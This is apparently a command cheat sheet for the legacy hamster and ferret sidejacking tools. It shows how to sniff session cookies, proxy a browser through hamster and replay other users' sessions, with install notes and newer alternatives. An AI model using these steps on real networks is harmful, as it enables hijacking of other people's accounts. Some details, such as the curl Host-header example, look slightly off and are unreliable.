# Introduction
+ hamster is a local proxy that replays session cookies captured by ferret — a classic sidejacking demo.
+ Combined with ferret (the sniffer), hamster acts as the "browser proxy" that replays other users' sessions.
+ Trusted to demo HTTP session hijacking on unencrypted networks (old "Firesheep"-style attacks).
+ Historically shipped alongside ferret; both are legacy now but still illustrate cookie-theory perfectly.

# Commands
1. **Start hamster with a working directory (it defaults to /tmp/hamstersidejack):**
```bash
$ hamster
```
+ It serves hamster's own control UI at http://localhost:1235 and proxies requests on port 5000.

2. **Point your browser through hamster as a proxy:**
```bash
$ firefox --proxy-server http://127.0.0.1:5000
```
+ Then browse to http://hamster/ in the proxied browser to see the control panel and the list of captured cookies.

3. **Verify the working directory with ferret's captured cookie file:**
```bash
$ ls /tmp/hamstersidejack
$ cat /tmp/hamstersidejack/cookies.txt
```
+ Note the typo in some docs ("cooikies") — the file is usually `cookies.txt`; it is fed to hamster.

4. **Run ferret to feed hamster (on a machine where ferret is available):**
```bash
$ ferret -i 0
```
+ Ferret dumps cookie data that hamster reads — pick "Adapter" settings matching your capture interface.

5. **Inspect a hijacked target's site in the hamster UI:**
```bash
$ curl --proxy http://127.0.0.1:5000 http://example.com -H "Host: target.com"
```
+ requests sent through the proxy replay whatever cookies ferret marked as belonging to that site.

## Options
+ Default ports: 5000 = proxy listener, 1235 = hamster web UI.
+ `/tmp/hamstersidejack` — default working dir where captured cookies/sessions are stored.
+ No CLI switches in modern builds — hamster's control is mostly through its browser UI.

## Notes
+ Install on Kali: historically `apt install hamster-sidejack`; newer Kali may have removed the package — use `apt search hamster`.
+ Arch: not really packaged; `yay -S hamster-sidejack` may exist in the AUR from archived sources.
+ Pair only with HTTP traffic — modern site-wide HTTPS killed this attack's practical scope.
+ For fresh equivalents, look at `bettercap`, `wifipumpkin3`'s session plugins, or Firesheep-style browser extensions.
+ Keep cookies.txt with correct permissions — anyone on the box can replay stolen sessions.
